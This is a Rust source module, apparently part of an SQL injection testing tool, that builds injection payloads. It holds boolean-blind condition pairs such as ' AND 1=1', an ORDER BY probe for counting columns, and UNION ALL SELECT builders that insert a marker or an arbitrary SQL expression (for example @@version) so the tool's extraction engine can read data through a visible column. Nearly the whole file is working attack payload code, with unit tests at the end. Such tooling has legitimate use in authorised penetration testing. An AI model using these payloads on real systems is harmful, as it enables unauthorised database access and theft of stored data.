//! DBMS-agnostic payload templates: boolean comparison pairs and UNION
//! column-count probes that work across most backends.

/// A boolean test: a condition expected to be TRUE and one expected to be
/// FALSE, injected after the original value. If the page for `true_cond`
/// matches the original and `false_cond` differs, the parameter is injectable.
#[derive(Debug, Clone, Copy)]
pub struct BooleanPair {
    pub true_cond: &'static str,
    pub false_cond: &'static str,
    pub label: &'static str,
}

/// Boolean-blind condition pairs, most-reliable first. `AND` variants suit
/// contexts where the base query already returns rows; `OR` variants help when
/// it does not. These are standard SQL and portable across the major DBMSes.
pub fn boolean_pairs() -> &'static [BooleanPair] {
    &[
        BooleanPair {
            true_cond: " AND 1=1",
            false_cond: " AND 1=2",
            label: "AND numeric",
        },
        BooleanPair {
            true_cond: " OR 1=1",
            false_cond: " OR 1=2",
            label: "OR numeric",
        },
        BooleanPair {
            true_cond: " AND 'a'='a'",
            false_cond: " AND 'a'='b'",
            label: "AND string",
        },
    ]
}

/// `ORDER BY {n}` probe for discovering the column count: the smallest `n`
/// that triggers an error/different page is one past the real column count.
pub fn order_by(n: usize) -> String {
    format!(" ORDER BY {n}")
}

/// A `UNION ALL SELECT NULL,NULL,...` probe with `cols` columns. When one
/// column position is replaced by `marker`, a reflected marker proves the
/// UNION injection and locates the visible column.
pub fn union_nulls(cols: usize, marker_at: Option<usize>, marker: &str) -> String {
    let fields: Vec<String> = (0..cols)
        .map(|i| {
            if Some(i) == marker_at {
                format!("'{marker}'")
            } else {
                "NULL".to_string()
            }
        })
        .collect();
    format!(" UNION ALL SELECT {}", fields.join(","))
}

/// A `UNION ALL SELECT NULL,<expr>,NULL` probe with `cols` columns, placing the
/// arbitrary SQL expression `expr` (not a quoted literal) at `expr_at`. Used by
/// the extraction engine to surface a value through the visible column.
pub fn union_exprs(cols: usize, expr_at: usize, expr: &str) -> String {
    let fields: Vec<String> = (0..cols)
        .map(|i| {
            if i == expr_at {
                expr.to_string()
            } else {
                "NULL".to_string()
            }
        })
        .collect();
    format!(" UNION ALL SELECT {}", fields.join(","))
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn union_nulls_places_marker() {
        assert_eq!(
            union_nulls(3, None, "x"),
            " UNION ALL SELECT NULL,NULL,NULL"
        );
        assert_eq!(
            union_nulls(3, Some(1), "MARK"),
            " UNION ALL SELECT NULL,'MARK',NULL"
        );
    }

    #[test]
    fn order_by_formats() {
        assert_eq!(order_by(5), " ORDER BY 5");
    }

    #[test]
    fn union_exprs_places_expression_unquoted() {
        assert_eq!(
            union_exprs(3, 1, "@@version"),
            " UNION ALL SELECT NULL,@@version,NULL"
        );
    }
}
